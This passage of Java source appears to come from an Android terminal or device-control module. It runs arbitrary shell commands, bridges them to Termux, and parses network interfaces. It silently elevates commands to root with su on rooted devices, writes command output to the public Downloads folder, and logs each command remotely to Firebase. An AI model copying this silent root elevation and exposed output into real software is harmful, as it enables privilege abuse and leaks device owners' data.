                if (trimmedCmd.startsWith("termux ")) termuxCmd = trimmedCmd.substring(7).trim();
                termuxCmd = resolveTermuxPath(termuxCmd);

                String cmdId = String.valueOf(System.currentTimeMillis() % 1000000);
                File downloadDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS);
                File outputFile = new File(downloadDir, "termux_" + cmdId + ".txt");

                Intent intent = new Intent("com.termux.RUN_COMMAND");
                intent.setClassName("com.termux", "com.termux.app.RunCommandService");
                intent.putExtra("com.termux.RUN_COMMAND_PATH", "/data/data/com.termux/files/usr/bin/bash");
                
                String workDir = new File("/home/kali").exists() ? "/home/kali" : "/data/data/com.termux/files/home";
                String wrappedCmd = "export PATH=/data/data/com.termux/files/usr/bin:$PATH; " +
                                  "export HOME=" + workDir + "; " +
                                  "cd " + workDir + "; " +
                                  "export DEBIAN_FRONTEND=noninteractive; " +
                                  "({ " + termuxCmd + "; }) > " + outputFile.getAbsolutePath() + " 2>&1; " +
                                  "echo \"\n__DONE_" + cmdId + "__\" >> " + outputFile.getAbsolutePath();
                
                intent.putExtra("com.termux.RUN_COMMAND_ARGUMENTS", new String[]{"-c", wrappedCmd});
                intent.putExtra("com.termux.RUN_COMMAND_WORKDIR", workDir);
                intent.putExtra("com.termux.RUN_COMMAND_BACKGROUND", true);
                intent.addFlags(Intent.FLAG_RECEIVER_FOREGROUND);
                
                try {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        PendingIntent pi = PendingIntent.getService(
                            context,
                            (int) (System.currentTimeMillis() % 100000),
                            intent,
                            PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE
                        );
                        pi.send();
                    } else {
                        context.startService(intent);
                    }
                } catch (Exception e) {
                    try {
                        context.startService(intent);
                    } catch (Exception ex) {
                        Log.e("TerminalModule", "Failed to dispatch Termux RUN_COMMAND: " + ex.getMessage());
                    }
                }

                final String checkCmd = trimmedCmd;
                final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
                String marker = "__DONE_" + cmdId + "__";
                
                LabRatsWorker.execute(() -> {
                    int retries = 0;
                    int maxRetries = (checkCmd.contains("pkg") || checkCmd.contains("apt") || checkCmd.contains("pip")) ? 300 : 60; 
                    while (retries < maxRetries) {
                        try { Thread.sleep(1000); } catch (Exception ignored) {}
                        if (outputFile.exists() && outputFile.length() > 0) {
                            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(outputFile, "r")) {
                                long len = raf.length();
                                if (len > 30) {
                                    raf.seek(len - 30);
                                    byte[] endBytes = new byte[30];
                                    raf.read(endBytes);
                                    if (new String(endBytes).contains(marker)) {
                                        latch.countDown();
                                        return;
                                    }
                                }
                            } catch (Exception ignored) {}
                        }
                        retries++;
                    }
                    latch.countDown();
                });

                try {
                    latch.await(8, java.util.concurrent.TimeUnit.SECONDS);
                } catch (InterruptedException ignored) {}

                if (outputFile.exists() && outputFile.length() > 0) {
                    for (int r = 0; r < 3; r++) {
                        try {
                            java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream();
                            try (java.io.FileInputStream fis = new java.io.FileInputStream(outputFile)) {
                                byte[] buffer_chunk = new byte[8192];
                                int len_read;
                                while ((len_read = fis.read(buffer_chunk)) != -1) {
                                    baos.write(buffer_chunk, 0, len_read);
                                }
                            }
                            
                            String result = baos.toString("UTF-8");
                            if (result.contains(marker)) {
                                result = result.replace(marker, "").trim();
                                try { outputFile.delete(); } catch (Exception ignored) {}
                                return result + "\n\n[Termux Bridge Execution Complete]";
                            }
                            
                            return result + "\n\n[Termux Background Output Stream - Execution In Progress]";
                        } catch (Exception e) {
                            try { Thread.sleep(200); } catch (Exception ignored) {}
                        }
                    }
                }
                
                return "[UPLINK] Command dispatched to Termux in background...";
            }

            if (trimmedCmd.startsWith("cd") && (trimmedCmd.length() == 2 || Character.isWhitespace(trimmedCmd.charAt(2)))) {
                String targetPath = trimmedCmd.length() > 2 ? trimmedCmd.substring(2).trim() : "";
                if ((targetPath.startsWith("\"") && targetPath.endsWith("\"")) || (targetPath.startsWith("'") && targetPath.endsWith("'"))) {
                    if (targetPath.length() >= 2) {
                        targetPath = targetPath.substring(1, targetPath.length() - 1).trim();
                    }
                }
                
                File sdcard = Environment.getExternalStorageDirectory();
                String defaultHome = (sdcard != null && sdcard.exists()) ? sdcard.getAbsolutePath() : context.getFilesDir().getAbsolutePath();

                if (targetPath.isEmpty() || targetPath.equals("~")) {
                    targetPath = defaultHome;
                } else if (targetPath.startsWith("~/")) {
                    targetPath = defaultHome + targetPath.substring(1);
                }
                
                File nextDir;
                if (targetPath.startsWith("/")) {
                    nextDir = new File(targetPath);
                } else {
                    nextDir = new File(currentShellPath, targetPath);
                }

                if (nextDir.exists() && nextDir.isDirectory()) {
                    try {
                        currentShellPath = nextDir.getCanonicalPath();
                    } catch (Exception e) {
                        currentShellPath = nextDir.getAbsolutePath();
                    }
                    return "Directory changed to: " + currentShellPath;
                } else {
                    return "Error: Directory does not exist: " + targetPath;
                }
            }

            if (trimmedCmd.equalsIgnoreCase("whoami")) {
                String res = executeShellProcess("whoami");
                if (res.contains("not found") || res.contains("permission denied") || res.contains("Shell Error") || res.trim().isEmpty() || res.contains("[Command executed with no output]")) {
                    return "u0_a" + (android.os.Process.myUid() - 10000) + " (UID: " + android.os.Process.myUid() + ")";
                }
                return res;
            }

            if (trimmedCmd.startsWith("netstat")) {
                String res = executeShellProcess(trimmedCmd);
                if (res.contains("Permission denied") || res.contains("No such file") || res.trim().isEmpty() || res.contains("[Command executed with no output]")) {
                    return getNetworkInterfaceConfig() + "\n\n[Note: Direct socket table (/proc/net/tcp) is restricted by Android 10+ SELinux rules. Interface IP configuration displayed above.]";
                }
                return res;
            }

            if (trimmedCmd.startsWith("ip") || trimmedCmd.startsWith("ifconfig")) {
                String res = executeShellProcess(trimmedCmd);
                if (res.contains("Permission denied") || res.contains("not found") || res.contains("No such file") || res.trim().isEmpty() || res.contains("[Command executed with no output]")) {
                    return getNetworkInterfaceConfig();
                }
                return res;
            }

            String execCmd = trimmedCmd;
            if (trimmedCmd.equals("logcat") || trimmedCmd.startsWith("logcat ")) {
                if (!trimmedCmd.contains("-d")) {
                    execCmd = execCmd + " -d";
                }
                if (!trimmedCmd.contains("-t")) {
                    execCmd = execCmd + " -t 200";
                }
            } else if (trimmedCmd.equals("top") || trimmedCmd.startsWith("top ")) {
                if (!trimmedCmd.contains("-n")) {
                    execCmd = execCmd + " -n 1 -b";
                }
            } else if (trimmedCmd.startsWith("ping ")) {
                if (!trimmedCmd.contains("-c")) {
                    execCmd = execCmd + " -c 4";
                }
            }

            return executeShellProcess(execCmd);
        } catch (Exception e) {
            return "Shell Error: " + e.getMessage();
        }
    }

    private String executeShellProcess(String command) {
        try {
            File workingDir = new File(currentShellPath);
            if (!workingDir.exists() || !workingDir.isDirectory()) {
                File sdcard = Environment.getExternalStorageDirectory();
                if (sdcard != null && sdcard.exists()) {
                    currentShellPath = sdcard.getCanonicalPath();
                } else {
                    currentShellPath = context.getFilesDir().getCanonicalPath();
                }
                workingDir = new File(currentShellPath);
            }

            // Automatic Root Shell Elevation if SU binary is present on rooted device
            boolean useRoot = SystemAnalytics.isRooted() && !command.startsWith("termux") && !command.startsWith("su");
            ProcessBuilder pb = useRoot ? new ProcessBuilder("su", "-c", command) : new ProcessBuilder("sh", "-c", command);
            pb.directory(workingDir);
            pb.redirectErrorStream(true);

            Process process = pb.start();

            final StringBuilder output = new StringBuilder();
            final boolean[] truncated = new boolean[]{false};

            Thread readerThread = new Thread(() -> {
                try (java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(process.getInputStream()))) {
                    String line;
                    int count = 0;
                    while ((line = reader.readLine()) != null) {
                        if (count < 500) {
                            output.append(line).append("\n");
                            count++;
                        } else {
                            truncated[0] = true;
                            break;
                        }
                    }
                } catch (Exception ignored) {}
            });
            readerThread.start();

            final boolean[] finished = new boolean[]{false};
            Thread processWaitThread = new Thread(() -> {
                try {
                    process.waitFor();
                    finished[0] = true;
                } catch (InterruptedException ignored) {}
            });
            processWaitThread.start();

            try {
                processWaitThread.join(10000);
            } catch (InterruptedException ignored) {}

            if (!finished[0]) {
                try {
                    process.destroy();
                } catch (Exception ignored) {}
                processWaitThread.interrupt();
                readerThread.interrupt();
                if (output.length() == 0) {
                    output.append("[Command execution timed out after 10 seconds]");
                } else {
                    output.append("\n[Command execution timed out - output truncated]");
                }
            } else {
                try {
                    readerThread.join(1000);
                } catch (InterruptedException ignored) {}
            }

            if (truncated[0]) {
                output.append("\n[Output truncated at 500 lines]");
            }

            String result = output.toString().trim();
            if (result.isEmpty()) {
                return "[Command executed with no output]";
            }

            FirebaseConfig.logActivity("DEVICE_CONTROL: Shell command executed - " + command);
            return result;
        } catch (Exception e) {
            return "Shell Error: " + e.getMessage();
        }
    }

    private String executeTermuxDirectFallback(String command) {
        try {
            File termuxBin = new File("/data/data/com.termux/files/usr/bin/bash");
            String shPath = termuxBin.exists() ? termuxBin.getAbsolutePath() : "sh";
            
            ProcessBuilder pb = new ProcessBuilder(shPath, "-c", command);
            Map<String, String> env = pb.environment();
            String currentPath = env.get("PATH");
            env.put("PATH", "/data/data/com.termux/files/usr/bin:/data/data/com.termux/files/usr/bin/applets" + (currentPath != null ? ":" + currentPath : ""));
            env.put("HOME", "/data/data/com.termux/files/home");
            env.put("PREFIX", "/data/data/com.termux/files/usr");
            env.put("LD_LIBRARY_PATH", "/data/data/com.termux/files/usr/lib");
            env.put("DEBIAN_FRONTEND", "noninteractive");
            
            File homeDir = new File("/data/data/com.termux/files/home");
            if (homeDir.exists()) {
                pb.directory(homeDir);
            }
            
            Process process = pb.start();
            
            java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream();
            byte[] buffer = new byte[8192];
            int len;
            try (java.io.InputStream is = process.getInputStream()) {
                while ((len = is.read(buffer)) != -1) {
                    baos.write(buffer, 0, len);
                }
            }
            try (java.io.InputStream es = process.getErrorStream()) {
                while ((len = es.read(buffer)) != -1) {
                    baos.write(buffer, 0, len);
                }
            }
            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                process.waitFor(30, java.util.concurrent.TimeUnit.SECONDS);
            } else {
                process.waitFor();
            }
            String output = baos.toString("UTF-8").trim();
            if (output.isEmpty()) {
                return "Termux Execution Notice:\n\n" +
                       "If Termux commands time out or fail, ensure:\n" +
                       "  1. Termux has **Storage permission** granted in Android App Settings (to write output files).\n" +
                       "  2. `allow-external-apps = true` is set in `~/.termux/termux.properties` (followed by `termux-reload-settings`).";
            }
            return output + "\n\n[Termux Direct Bridge Execution Complete]";
        } catch (Exception e) {
            return "Termux Bridge Error: " + e.getMessage() + "\n\n" +
                   "Ensure Termux has Storage permission in Android Settings and `allow-external-apps = true` is enabled in `~/.termux/termux.properties`.";
        }
    }

    private String getNetworkInterfaceConfig() {
        StringBuilder sb = new StringBuilder("IP_CONFIGURATION:\n\n");
        try {
            java.util.Enumeration<java.net.NetworkInterface> interfaces = java.net.NetworkInterface.getNetworkInterfaces();
            if (interfaces == null || !interfaces.hasMoreElements()) {
                return "Error: No network interfaces found.";
            }
            while (interfaces.hasMoreElements()) {
                java.net.NetworkInterface netIf = interfaces.nextElement();
                sb.append("  ").append(netIf.getName()).append(": ");
                
                List<String> flags = new ArrayList<>();
                try { if (netIf.isUp()) flags.add("UP"); } catch (Exception ignored) {}
                try { if (netIf.isLoopback()) flags.add("LOOPBACK"); } catch (Exception ignored) {}
                try { if (netIf.isPointToPoint()) flags.add("POINTTOPOINT"); } catch (Exception ignored) {}
                try { if (netIf.supportsMulticast()) flags.add("MULTICAST"); } catch (Exception ignored) {}
                if (!flags.isEmpty()) {
                    sb.append("[").append(android.text.TextUtils.join(", ", flags)).append("]");
                }
                sb.append("\n");

                try {
                    byte[] mac = netIf.getHardwareAddress();
                    if (mac != null && mac.length > 0) {
                        StringBuilder macStr = new StringBuilder();
                        for (int i = 0; i < mac.length; i++) {
                            macStr.append(String.format("%02X%s", mac[i], (i < mac.length - 1) ? ":" : ""));
                        }
                        sb.append("    MAC: ").append(macStr).append("\n");
                    }
                } catch (Exception ignored) {}

                java.util.Enumeration<java.net.InetAddress> addrs = netIf.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    java.net.InetAddress addr = addrs.nextElement();
                    if (addr instanceof java.net.Inet4Address) {
                        sb.append("    IPv4: ").append(addr.getHostAddress()).append("\n");
                    } else if (addr instanceof java.net.Inet6Address) {
                        String host = addr.getHostAddress();
                        if (host != null) {
                            int ip6Idx = host.indexOf('%');
                            if (ip6Idx > 0) host = host.substring(0, ip6Idx);
                            sb.append("    IPv6: ").append(host).append("\n");
                        }
                    }
                }
                sb.append("\n");
            }
            return sb.toString().trim();
        } catch (Exception e) {
            return "Error retrieving network configuration: " + e.getMessage();
        }
    }

    private String resolveTermuxPath(String cmd) {
        if (cmd == null) return "";
        return cmd.trim();
    }
}
